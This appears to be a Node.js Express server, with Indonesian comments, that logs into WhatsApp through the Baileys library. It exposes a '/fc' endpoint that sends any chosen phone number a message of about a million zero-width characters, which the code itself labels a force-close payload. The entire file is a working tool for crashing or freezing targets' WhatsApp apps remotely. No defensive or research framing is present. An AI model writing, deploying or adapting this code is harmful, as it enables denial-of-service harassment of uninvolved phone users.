const express = require('express');
const { default: makeWASocket, useMultiFileAuthState, DisconnectReason } = require('@whiskeysockets/baileys');
const pino = require('pino');
const qrcode = require('qrcode-terminal');

const app = express();
app.use(express.json());

let sock;

async function connectToWhatsApp() {
    const { state, saveCreds } = await useMultiFileAuthState('auth_info_baileys');
    
    sock = makeWASocket({ 
        auth: state, 
        printQRInTerminal: false, 
        logger: pino({ level: 'silent' }),
        browser: ["Ubuntu", "Chrome", "20.0.04"]
    });
    
    sock.ev.on('creds.update', saveCreds);
    
    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect, qr } = update;
        
        if (qr) {
            console.log('\n=== SCAN QR DI BAWAH INI (Buka Log Render) ===');
            qrcode.generate(qr, { small: true });
        }
        
        if (connection === 'close') {
            const shouldReconnect = lastDisconnect.error?.output?.statusCode !== DisconnectReason.loggedOut;
            if (shouldReconnect) {
                console.log('Koneksi terputus, mencoba menyambung ulang...');
                connectToWhatsApp();
            } else {
                console.log('Sesi WA Logout, silakan scan ulang.');
            }
        } else if (connection === 'open') {
            console.log('✅ WhatsApp siap menerima request!');
        }
    });
}
connectToWhatsApp();

app.post('/fc', async (req, res) => {
    const { phone } = req.body;
    
    if (!phone) return res.status(400).json({ error: 'Nomor target wajib' });
    if (!sock) return res.status(500).json({ error: 'WhatsApp belum terhubung' });

    try {
        const jid = phone + '@s.whatsapp.net';
        
        const payload = '\u200B'.repeat(500000) + '\u200C'.repeat(500000) + 'SYSTEM ERROR';
        
        await sock.sendMessage(jid, { text: payload });
        
        res.json({ status: 'ok', message: 'Payload FC berhasil dikirim' });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server berjalan di port ${PORT}`));
module.exports = app;
